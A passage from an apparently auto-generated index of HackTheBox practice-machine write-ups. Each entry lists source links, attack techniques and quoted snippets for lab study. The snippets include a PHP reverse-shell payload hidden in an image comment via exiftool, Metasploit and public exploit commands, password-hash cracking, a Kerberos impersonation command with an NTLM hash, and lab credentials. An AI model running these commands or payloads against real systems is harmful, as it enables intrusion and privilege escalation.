  - `443/tcp open ssl/http Apache httpd 2.4.46 (OpenSSL/1.1.1 j PHP/7.3.27)`
  - `5000/tcp open http Apache httpd 2.4.46 (OpenSSL/1.1.1 j PHP/7.3.27)`

## Mailing
- Source : `achines/easy/README.md` — https://blog.bravosec.net/posts/HackTheBox-Writeup-Mailing/
- Techniques indexées : Path traversal to read hMailServer config, CVE-2024-21413 MonikerLink NTLM theft via email, CVE-2023-2255 LibreOffice for admin
  - `configuration file, revealing the Administrator password hash. Cracking this hash provides the Administrator password for the email account. We leverage`
  - `Client side attack - Microsoft Outlook : RCE (CVE-2024-21413)`
  - `git clone https://github.com/xaitax/CVE-2024-21413-Microsoft-Outlook-Remote-Code-Execution-Vulnerability`
  - `-[~/htb/Mailing/exploit/CVE-2024-21413-Microsoft-Outlook-Remote-Code-Execution-Vulnerability]`
  - `python CVE-2024-21413.py`
  - `hashcat loot/ntlm.hash /opt/wordlists/rockyou.txt`
  - `20240303 Git 2.44.0 The Git Development Community C:`
  - `20240408 Python Launcher 3.12.2150.0 Python Software Foundation`

## Mirai
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-mirai-walkthrough/
- Techniques indexées : Access Pi-hole admin panel, SSH with default pi:raspberry credentials, recover root flag from USB
  - `Firstly let’s enumerate ports in context to identify running services and open ports of victim’s machine by using the most popular tool Nmap.`
  - `nmap -p- -A <IP> --open`
  - `Nmap has done a remarkable job by dumping the details of services running on open port 22 53, 80, 1031, 32400, 32469.`
  - `So we tried default ssh credentials on the Raspberry Pi.`
  - `sudo -l command`

## Mirai
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=SRmvRGUuuno
- Techniques indexées : Access Pi-hole admin panel, SSH with default pi:raspberry credentials, recover root flag from USB

## MonitorsTwo
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=dJfbogs8Yz0
- Techniques indexées : Exploit Cacti (CVE-2022-46169) for shell in container, find MySQL creds, capsh SUID in container, CVE-2021-41091 Docker escape for root

## MonitorsTwo — HackTheBox [writeup]
- Source : `achines/easy/README.md` — https://medium.com/@jules1luv/monitorstwo-hackthebox-writeup-3ed2b76ba833
- Techniques indexées : Exploit Cacti (CVE-2022-46169) for shell in container, find MySQL creds, capsh SUID in container, CVE-2021-41091 Docker escape for root
  - `> sudo nmap -p- -sV -sC -A — min-rate 1000 — max-retries 5 monitorstwo.htb`
  - `Starting Nmap 7.93 ( https://nmap.org ) at 1970-01-01 18:01 EDT`
  - `And we get hashes for marcus user. After bruteforcing the hash we can ssh to marcus@monitorstwo.htb with the password “funkymonkey”.`
  - `First of all, I started by using Nmap scan:`
  - `Nmap scan report for bookworm.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)`
  - `No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).`
  - `On [http://monitorstwo.htb/](http://monitorstwo.htb/) we see Cacti Framework Version 1.2.22 is being hosted. And it is vulnerable to CVE-2022–46169 RCE.`

## Netmon
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-netmon/
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-02 22:43 EST`
  - `We can get RCE using Powershell scripts running as sensors in PRTG`
  - `The nmap scan shows that anonymous FTP is allowed and that PRTG is running on the webserver.`
  - `# nmap -sC -sV -F <IP>`
  - `Nmap scan report for netmon.htb (<IP>)`
  - `445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds`
  - `Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows`
  - `In the nmap scan, the script identified that the FTP server allows anonymous access. Because we’re not constrained to`

## Netmon
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/netmon/
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM
  - `nmap -sV -sT -sC netmon.htb`
  - `RCE, Root Flag`
  - `CVE-2018-9276`
  - `this exploit`

## Netmon
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/more-challenging-than-oscp/netmon-writeup-w-o-metasploit
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM
  - `The exploit seems to have not copied properly from searchsploit. So instead, manually copy the exploit rom`
  - `It’s vulnerable to an authenticated remote code execution (RCE) vulnerability.`
  - `Exploitation #1: CVE 2018–9276 Exploit Script`
  - `We need to first log in and grab our session cookies. We can do that by intercepting the request in Burp.`
  - `. Then rerun the exploit.`
  - `Exploitation #2: Manual Command Injection`
  - `, let’s test out command injection by pinging our attack machine.`
  - `We get a hit back, so this is definitely vulnerable to a command injection.`

## Netmon
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=ZxvgniJXbOo
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM

## Netmon
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-netmon-walkthrough/
- Techniques indexées : Access FTP to find PRTG config with credentials, exploit PRTG Network Monitor for SYSTEM
  - `Network Scanning (Nmap)`
  - `Exploiting RCE`
  - `Let’s start off with scanning with the nmap to check open ports.`
  - `nmap -A <IP>`
  - `this exploit`
  - `On further researching on the internet about this exploit, we found`
  - `python psexec.py 'pentest:P3nT3st!@<IP>'`

## Networked
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-networked-walkthrough/
- Techniques indexées : Upload PHP shell via image extension bypass, crontab script command injection for root
  - `And when I scanned the /upload.php file in the web browser, I found that the upload parameter allows users to upload any image file.`
  - `File Upload Exploit`
  - `exiftool -Comment='<?php system("nc <IP> 1234 -e /bin/bash"); ?>' 1.png`
  - `Malicious file upload`
  - `Abusing Sudo Right`
  - `As we know the victim’s machine IP thus, we can start with Nmap scanning to identify the open ports and services running across it.`
  - `nmap -A <IP>`
  - `From this scanning result, we found that port 80 is open for HTTP. besides, port 22 is also open for SSH.`

## Networked
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-networked/
- Techniques indexées : Upload PHP shell via image extension bypass, crontab script command injection for root
  - `We can upload a PHP file with a double extension in the image gallery web application and get RCE`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-25 13:51 EDT`
  - `I’ll use my previous valid image file upload and add PHP code at the bottom of the payload and change the extension to`
  - `I use a command injection vulnerability in the`
  - `There’s another command injection vulnerability in the`
  - `root@kali:~# nmap -sC -sV -p- <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 7.4 (protocol 2.0)`

## Networked
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/networked-writeup-w-o-metasploit
- Techniques indexées : Upload PHP shell via image extension bypass, crontab script command injection for root
  - `The nmap/gobuster/nikto scans on this web server showed several promising directories/files: /backup, /icons, /uploads, index.php, lib.php, photos.php, uploads.php, /icons/README.`
  - `There’s a comment mentioning an upload and gallery pages that have not yet been linked to the index page. We found those pages during the gobuster scan.`
  - `Alright, we know how to bypass both validation checks, so we’re ready to run our exploit.`
  - `. Upload the file and intercept the request in Burp.`
  - `files. Maybe we can upload a php shell on the server.`
  - `function. This is a function that is used to compare two strings.`
  - `The “;” will end the “rm” command in the exec() function and run the nc command, which will send a reverse shell back to our machine.`
  - `and does a simple regex check on the input. Let’s view the permissions on that file.`

## Networked
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/networked/
- Techniques indexées : Upload PHP shell via image extension bypass, crontab script command injection for root
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-11-16 01:16 EET`
  - `vulnerability and a couple of command injection vulnerabilities. It’s a Linux box and its ip is`
  - `root@kali:~/Desktop/HTB/boxes/networked# nmap -sV -sT -sC -o nmapinitial networked.htb`
  - `Nmap scan report for networked.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 7.4 (protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 147.70 seconds`
  - `root@kali:~/Desktop/HTB/boxes/networked# gobuster -u http://networked.htb/ -w /usr/share/wordlists/dirb/common.txt`

## Nibbles
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=s_0GcRGv6Ds
- Techniques indexées : Guess admin credentials on NibbleBlog, upload PHP shell via My Image plugin, sudo for root

## Nibbles
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-nibble-walkthrough/
- Techniques indexées : Guess admin credentials on NibbleBlog, upload PHP shell via My Image plugin, sudo for root
  - `msf exploit(multi/http/nibbleblog_file_upload) > exploit`
  - `Then I check sudo rights for user “nibbler” and notice that sudo permission for script monitor.sh belongs to nibbler, which means he is authorized to modify this script.`
  - `Open ports and running services (Nmap)`
  - `Exploit NibbleBlog 4.0.3`
  - `so let’s initiate with nmap port enumeration.`
  - `nmap -A <IP>`
  - `As you can see in the given screenshot that we have two services running on our Target Machine, ssh and HTTP on ports 22 and 80 respectively.`
  - `Then we use curl to send http request on http://<IP> and notice /nibbleblog/ which could be any web directory.`

## Nibbles
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/nibbles-writeup-w-o-metasploit
- Techniques indexées : Guess admin credentials on NibbleBlog, upload PHP shell via My Image plugin, sudo for root
  - `Navigate to the shell upload exploit`
  - `The vulnerability is in the “My image” plugin that allows the upload of PHP files. So it would allow us to upload a PHP reverse shell.`
  - `Let’s first upgrade to a better shell. Python is not installed but python 3 is.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`

## OpenAdmin
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-openadmin/
- Techniques indexées : Exploit OpenNetAdmin RCE, pivot via password reuse, read SSH key via internal Apache, sudo nano for root
  - `After cracking the hash, log into the application and find an encrypted SSH private key`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-04 14:41 EST`
  - `and a quick search on exploit-db shows I can get RCE by exploiting a bug in the application.`
  - `After executing the exploit I have RCE as user`
  - `The internal site contains the SSH private key for the joanna user. It’s encrypted but I can crack it easily with john the ripper:`
  - `Find the OpenNetAdmin page and use a remote code execution exploit to get access to user www-data`
  - `The DB credentials from the OpenNetAdmin configuration file are re-used for SSH access as user jimmy`
  - `Find another internal website running and get a SHA512 hash from the PHP code`

## OpenAdmin
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-open-admin-box-walkthrough/
- Techniques indexées : Exploit OpenNetAdmin RCE, pivot via password reuse, read SSH key via internal Apache, sudo nano for root
  - `python3 ona-rce.py exploit http://<IP>/ona/`
  - `python /usr/share/john/ssh2john.py id_rsa >> hash.txt`
  - `Python script ona-rce.py`
  - `python3 ona-rce.py check http://<IP>/ona/`
  - `In the process of recon, we have done the port scanning using Nmap scan as we know ssh port 22 is open.`
  - `john –wordlist=/usr/share/wordlists/rockyou.txt hash.txt`
  - `Abusing Sudo`
  - `We will start our recon by using Nmap scan to find the open ports and the version of our target.`

## OpenAdmin
- Source : `achines/easy/README.md` — https://chr0x6eos.github.io/2020/05/02/htb-OpenAdmin.html
- Techniques indexées : Exploit OpenNetAdmin RCE, pivot via password reuse, read SSH key via internal Apache, sudo nano for root
  - `In order to evade bad characters and other issues, I am going to host the reverse shell with a python webserver and use the RCE to access and execute my payload.`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Finding RCE exploit`
  - `Running searchsploit, a RCE (remote code execution) exploit is found:`
  - `OpenNetAdmin 18.1.1 - Command Injection Exploit (Metasploit) | exploits/php/webapps/47772.rb`
  - `As we have the possibility to login via SSH, we can portforward the http-traffic through the SSH-tunnel to the port and browse the page normally.`
  - `Using john we can extract and crack the hash of the rsa private-key:`
  - `john joanna-key.hash`

## OpenAdmin
- Source : `achines/easy/README.md` — https://ivanitlearning.wordpress.com/2020/09/24/hackthebox-openadmin/
- Techniques indexées : Exploit OpenNetAdmin RCE, pivot via password reuse, read SSH key via internal Apache, sudo nano for root
  - `As with RCE intercept in Burp, copy over the HTTP headers and url-encode the payload.`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `OpenNetAdmin 18.1.1 - Command Injection Exploit (Metasploit) | php/webapps/47772.rb`
  - `URL-encode the payload as well. After sending the request in repeater, we see pings at our listener, confirming the exploit works.`
  - `Run the payload in the pseudo shell provided by the exploit.`
  - `Bypass jimmy with curl`
  - `or login from outside with SSH with the same mysql password. This is with ssh`
  - `Exploit Title | Path`

## OpenAdmin Walkthrough HackTheBox
- Source : `achines/easy/README.md` — https://musyokaian.medium.com/openadmin-walkthrough-hackthebox-8ab40e4072a5
- Techniques indexées : Exploit OpenNetAdmin RCE, pivot via password reuse, read SSH key via internal Apache, sudo nano for root
  - `I decided to use the curl command alone without the additional arguments used in the bash script. The payload is as written below`
  - `I used **ssh2john** which is a python script that converts the key into a format that john the ripper can understand and crack the passphrase`
  - `And finaly we got the passphrase **bloodninjas**. Now we can log into the box via ssh using the private key after giving it the appropriate permissions **(chmod 600 private_key)**`
  - `We’ll start off with a NMAP scan to find the ports that are open on the box`
  - `And got nothing that i could exploit`
  - `And still didn’t find a low hanging fruit that i could exploit`
  - `I decided to use the bash script exploit since metasploit automates everything. I copied to my working directory and decided to take a look`
  - `I hosted a simple webserver using SimpleHTTP python module and downloaded the reverse shell to the box`

## Optimum
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/optimum-writeup-w-o-metasploit
- Techniques indexées : Exploit HttpFileServer RCE for user shell, MS16-032 for SYSTEM
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `To compile the exploit, we need to perform a few tasks:`
  - `Download the exploit and change the`

## Optimum
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-optimum-walkthrough/
- Techniques indexées : Exploit HttpFileServer RCE for user shell, MS16-032 for SYSTEM
  - `Upon looking for HFS v2.3 exploits on exploit-db using searchsploit we found an RCE exploit 39161.py`
  - `Modifying HFS RCE Exploit`
  - `python3 exploit.py <target IP> <target port>`
  - `. The exploit is available on exploit-db.com`
  - `To ease up the things, HFS v2.3 exploit is available in Metasploit too. We’ll just fire up Metasploit and execute the exploit`
  - `Finding public exploit for HFS`
  - `Setting up my SSH key in the victim’s authorized_keys file`
  - `CVE-2021-3129`

## Optimum
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=kWTnVBIpNsE
- Techniques indexées : Exploit HttpFileServer RCE for user shell, MS16-032 for SYSTEM

## Pandora
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/pandora-hackthebox-walkthrough/
- Techniques indexées : Enumerate SNMP for cleartext creds, port-forward Pandora FMS, chain SQLi + RCE, SUID binary PATH hijack for root
  - `CVE-2021-32099 SQL injection Exploitation`
  - `is there. From here, we can think about login in via SSH as SSH port is open and we can test with found credentials.`
  - `chmod +R 777 .ssh`
  - `SSH Key Generate`
  - `Let’s exploit it step by step.`
  - `nmap -sC -sV <IP>`
  - `From the nmap scan, we have found there were only two ports open, which are port`
  - `nmap -sU <IP>`

## Pandora
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=vSnB0AZDvjM
- Techniques indexées : Enumerate SNMP for cleartext creds, port-forward Pandora FMS, chain SQLi + RCE, SUID binary PATH hijack for root

## Paper
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=eI2k-M7Ugko
- Techniques indexées : Exploit WordPress draft content disclosure, find Rocket.Chat registration URL, abuse bot file read, Polkit CVE-2021-3560 for root

## PC
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=GCOQRP_jol0
- Techniques indexées : Enumerate gRPC service, SQL injection in app, find creds, exploit pyLoad (CVE-2023-0297) for root

## Perfection
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=zcVCLoMsOKA
- Techniques indexées : Bypass regex filter with newline, exploit Ruby ERB SSTI for shell, crack password hash using mail-revealed format mask, sudo for root

## Perfection | HackTheBox Walkthrough & Management Summary
- Source : `achines/easy/README.md` — https://medium.com/@jamesjarviscyber/perfection-hackthebox-walkthrough-management-summary-a493c71355ac
- Techniques indexées : Bypass regex filter with newline, exploit Ruby ERB SSTI for shell, crack password hash using mail-revealed format mask, sudo for root
  - `Perhaps it relates to directory traversal, or also curl. For now, let’s do a directory search:`
  - `The Burp Scan I ran a while ago brought nothing back, but just confirmed that there is a way to bypass the input in the calculator:`
  - `Let’s try a similar payload and try again with this a different URL encoded payload:`
  - `Ok, now we have this password, let’s try some sudo commands. Please note I have ommitted the correct sudo command intentionally!`
  - `Now let’s conduct an nmap scan on all ports, outputting the scan:`
  - `That’s interesting… now how to exploit this?`
  - `I decided to setup burp to give it a go.`
  - `Directory traversal?`

## PermX
- Source : `achines/easy/README.md` — https://b0rgch3n.github.io/2024/07/18/writeup-hackthebox-permx/
- Techniques indexées : Exploit Chamilo CVE-2023-4220 unrestricted file upload for RCE, symlink /etc/sudoers via ACL script to add sudo ALL for root
  - `we found an RCE vulnerability for this version:`
  - `CVE-2023-4220`
  - `The exploit script can be found on Github:`
  - `to listen and execute this exploit script to gain a reverse shell.`
  - `python3 main.py`
  - `set opetions and waiting exploit comleted`
  - `As usual, upload`
  - `” for SSH login, Successfully login as`

## Photobomb
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=wE5j2WLuMQI
- Techniques indexées : Find credentials in JavaScript file, command injection in image manipulation, sudo script with relative PATH for root

## Pilgrimage
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=Bnm2K9xUX0o
- Techniques indexées : Exploit ImageMagick (CVE-2022-44268) to read files, extract SQLite DB creds, Binwalk CVE-2022-4510 RCE for root

## Pilgrimage [Write Up] — Hack The Box
- Source : `achines/easy/README.md` — https://datafarm-cybersecurity.medium.com/pilgrimage-write-up-hack-the-box-fc6ace08a445
- Techniques indexées : Exploit ImageMagick (CVE-2022-44268) to read files, extract SQLite DB creds, Binwalk CVE-2022-4510 RCE for root
  - `Source: [https://github.com/exiftool/exiftool](https://github.com/exiftool/exiftool)`
  - `git clone https://github.com/voidz0r/CVE-2022-44268.git`
  - `### Dump git repository with git-dumper`
  - `Source: [https://github.com/arthaud/git-dumper](https://github.com/arthaud/git-dumper)`
  - `Source: [https://github.com/voidz0r/CVE-2022-44268](https://github.com/voidz0r/CVE-2022-44268)`
  - `จากนั้นเราก็ใช้โปรแกรม exiftool เพื่อเช็กดูว่ามี Payload เพิ่มเข้าไปที่รูปภาพจริงหรือไม่ โดยใช้คำสั่งดังนี้`
  - `หลังจากที่เราได้ credential มา เรายังไม่รู้ว่ามีอันไหนใช้ได้บ้าง โดยที่เราจะใช้ ssh ในการ Bruteforce ผู้ใช้งานโดยใช้โปรแกรม crackmapexec โดยใช้คำสั่ง ดังนี้`
  - `crackmapexec ssh <IP> -u <user> -p <password>`

## Postman
- Source : `achines/easy/README.md` — https://ivanitlearning.wordpress.com/2020/09/20/hackthebox-postman/
- Techniques indexées : Write SSH key via unauthenticated Redis, crack encrypted SSH key, Webmin RCE (CVE-2019-12840) as root
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Cracking encrypted private SSH keys with ssh2john and john`
  - `Redis-cli < 5.0 - Buffer Overflow (PoC) | linux/local/44904.py`
  - `, which may be unfamiliar if you haven’t used one before. I Googled for an exploit with terms “redis 4.0.9 exploit -postman”, came`
  - `. IppSec actually tries to upload a webshell to a suspected Web directory but found it had no write permissions.`
  - `Exploitation – upload public SSH keys`
  - `chmod u+s base64`
  - `We then use Burp’s encoder to base64 encode`

## Postman
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-postman-walkthrough/
- Techniques indexées : Write SSH key via unauthenticated Redis, crack encrypted SSH key, Webmin RCE (CVE-2019-12840) as root
  - `python /usr/share/john/ssh2john key > sshkey > hash`
  - `Further, I generate an ssh key pair using the ssh-keygen command given below:`
  - `Then we have used ssh2john to convert this SSH key into a crackable file with the help of John the ripper and further used the rockyou.txt wordlist for this.`
  - `john --wordlist=/usr/share/wordlists/rockyou.txt hash`
  - `msf exploit(webmin_packageup_rce) >exploit`
  - `As we know the machine IP of the victim, Nmap scans will begin with the identification of open ports and services across them.`
  - `nmap -p- <IP>`
  - `We find port 80 open for HTTP from this scanning study, and port 22 open for SSH, too. In addition, I have noticed port 1000 for webmin and the port 6379 for Redis is open.`

## Postman
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-postman/
- Techniques indexées : Write SSH key via unauthenticated Redis, crack encrypted SSH key, Webmin RCE (CVE-2019-12840) as root
  - `Use Matt’s credentials to log in to Webmin and exploit CVE-2019-12840 to get a shell as root`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-13 16:33 EDT`
  - `The other exploit for CVE-2019-12840 requires authentication so I wasn’t able to use it without creds.`
  - `We’re able to crack the hash with John after converting it with ssh2john.`
  - `we can see that Matt is specifically denied SSH access to the box so that’s why I couldn’t SSH in directly:`
  - `Use the unauthenticated Redis server to write our SSH public key to the redis user’s authorized_keys file`
  - `From the redis user shell, discover the private key for user Matt inside /opt directory and crack it with john`
  - `The ports show the box is running SSH, Apache, Redis and Webmin:`

## POSTMAN — HackTheBox WriteUp
- Source : `achines/easy/README.md` — https://medium.com/@v1per/postman-hackthebox-writeup-5d31df5bf6d9
- Techniques indexées : Write SSH key via unauthenticated Redis, crack encrypted SSH key, Webmin RCE (CVE-2019-12840) as root
  - `/usr/share/john/ssh2john.py id_rsa2 > hash.txtjohn --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`
  - `We need login creds for this. I tried to login in the webmin login page with Matt’s creds and it worked! So, we can use the exploit now. I ran this while a nc listener was set-up:`
  - `Running ffuf on port 80:`
  - `ffuf -w '/usr/share/wordlists/dirb/common.txt' -u '[http://postman.htb/FUZZ'](http://postman.htb/FUZZ') -t 64`
  - `First create a SSH key on your machine:`
  - `ssh-keygen -t rsa`
  - `Then let’s try to SSH into user **redis** with our id_rsa:`
  - `Let’s crack it using john:`

## Precious
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=jVjGCOqg3WU
- Techniques indexées : Exploit pdfkit CVE-2022-25765 command injection for shell, find creds in .bundle config, insecure Ruby YAML deserialization for root

## Previse
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=bFqb0n68M8Q
- Techniques indexées : Create account via request manipulation, find exec() command injection, crack MySQL hash, PATH hijack in SUID script for root

## RedPanda
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=HqIUffFdjuI
- Techniques indexées : SSTI in Java Spring Boot search for shell, exploit XXE in log parser cron job to read root SSH key

## Return
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=zCNx7aRnTjI
- Techniques indexées : Redirect printer LDAP config to capture creds, WinRM access, abuse Server Operators group service control for SYSTEM

## Sau
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=H6QfYGeGdGQ
- Techniques indexées : Exploit request-baskets SSRF (CVE-2023-27163) to access internal Maltrail, OS command injection (CVE-2023-27163) for shell, sudo systemctl for root

## ScriptKiddie
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=NoPhFSfO9hE
- Techniques indexées : Exploit CVE-2020-7384 msfvenom APK template command injection, incidentresponse cron abuse for root

## Sea
- Source : `achines/easy/README.md` — https://b0rgch3n.github.io/2024/08/26/writeup-hackthebox-sea/
- Techniques indexées : Exploit WonderCMS CVE-2023-41425 XSS for RCE, command injection in internal monitoring service for root
  - `python3 exploit.py`
  - `We always know that SSH won’t be the first choice,`
  - `Let’s see if there’s an exploit script available for it.`
  - `CVE-2023-41425`
  - `This is an exploit script that use an`
  - `exploit source code`
  - `So, download and execute the exploit script.`
  - `run exploit script`

## Sense
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-sense-walkthrough/
- Techniques indexées : Find credentials via directory brute-force, exploit pfSense command injection for root
  - `so let’s begin with nmap port enumeration.`
  - `nmap -A <IP> --open`
  - `We figured out that we should try searching for the pfsense version which is 2.1.3 on google. And as usual, it came out to be a Remote Command Execution Exploit.`
  - `Once we are assured of the username and password, we have used Metasploit exploit and got the meterpreter as you can see below.`
  - `use exploit/unix/http/pfsense_graph_injection_exec`

## Sense
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/sense-writeup-w-o-metasploit
- Techniques indexées : Find credentials via directory brute-force, exploit pfSense command injection for root
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `Before we move on to enumeration, let’s make a mental note about the nmap scan results.`
  - `Next, I ran gobuster to enumerate directories.`
  - `Let’s change our gobuster command to include extensions.`

## Shocker
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-shocker-walkthrough/
- Techniques indexées : Exploit Shellshock in CGI script for user shell, sudo perl for root
  - `Firstly let’s enumerate ports in context to identify running services and open ports of victim’s machine by using the most popular tool Nmap.`
  - `nmap -A <IP>`
  - `Awesome!! Nmap has done a remarkable job by dumping the details of services running on open port 80, 2222.`
  - `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
  - `msf exploit(apache_mod_cgi_bash_env_exec) >set rhost <IP>`
  - `msf exploit(apache_mod_cgi_bash_env_exec) >set lhost <IP>`
  - `msf exploit(apache_mod_cgi_bash_env_exec) >set targeturi /cgi-bin/user.sh`
  - `msf exploit(apache_mod_cgi_bash_env_exec) >expoit`

## Shocker
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=IBlTdguhgfY
- Techniques indexées : Exploit Shellshock in CGI script for user shell, sudo perl for root

## Shocker
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/shocker-writeup-w-o-metasploit
- Techniques indexées : Exploit Shellshock in CGI script for user shell, sudo perl for root
  - `Burp shouldn’t give you a response if the exploit worked. Go back to your listener and check if you got a shell back.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `We get a page that does not have links to any other pages. Therefore, we’ll run Gobuster to enumerate directories.`

## Shoppy
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=G_d-SiSoKdg
- Techniques indexées : NoSQL injection in login and search, crack user hash from Mattermost, docker group container escape for root

## Sightless
- Source : `achines/easy/README.md` — https://blog.bravosec.net/posts/HackTheBox-Writeup-Sightless/
- Techniques indexées : Exploit SQLPad CVE-2022-0944 template injection for container shell, crack /etc/shadow hash, Froxlor blind XSS to access KeePass DB for root
  - `# Nmap 7.94SVN scan initiated Thu Oct 3 18:26:44 2024 as: /usr/lib/nmap/nmap -sVC --version-all -T4 -Pn -vv -oA ./nmap/full_tcp_scan -p 21,22,80, <IP>`
  - `80 - SQLPad 6.10.0 : SSTI (CVE-2022-0944)`
  - `Exploit POC - https://github.com/shhrew/CVE-2022-0944`
  - `git clone https://github.com/shhrew/CVE-2022-0944`
  - `-[~/htb/Sightless/exploit/CVE-2022-0944]`
  - `"/home/kali/htb/Sightless/exploit/CVE-2022-0944/main.py"`
  - `Spray on ssh port`
  - `nmap/all_tcp_ports.nmap |`

## Soccer
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=j-APCR7TjSE
- Techniques indexées : Upload webshell via Tiny File Manager default creds, blind SQLi over WebSocket, doas privesc for root

## Squashed
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=1-a1V6PAZHI
- Techniques indexées : Mount NFS share, fake UID to write webshell for user, .Xauthority token to screenshot X11 for root password

## Stocker
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=JQ8jBi_GWSQ
- Techniques indexées : NoSQL injection to bypass Express.js login, HTML injection in PDF generator reads files via iframe, path wildcard sudo for root

## Support — Hackthebox walkthrough
- Source : `achines/easy/README.md` — https://kavigihan.medium.com/support-hackthebox-walkthrough-94d9de0c7b52
- Techniques indexées : Analyze .NET binary to extract LDAP creds, enumerate AD users/shares, abuse GenericAll on DC for Kerberos RBCD attack
  - `First, I used impacket’s `getST.py` to get a service ticket impersonating the administrator with the password hash we just got.`
  - `> `sudo responder -A -v -I eth0``
  - `> `impacket-getST support.htb/kavi$ -spn http/dc.support.htb -hashes :F79159BA40C86F7122602A9520CB4CAB -impersonate administrator``
  - `Nmap reveals quite a lot of open ports`
  - `> `nmap -p- -A -sC -sV <IP>``
  - `> `smbclient -L \\<IP>``
  - `> `smbclient \\<IP>\support-tools``
  - `Then I was easily able to find a **hard-coded password hash** that was used in the authentication process.`

## SwagShop
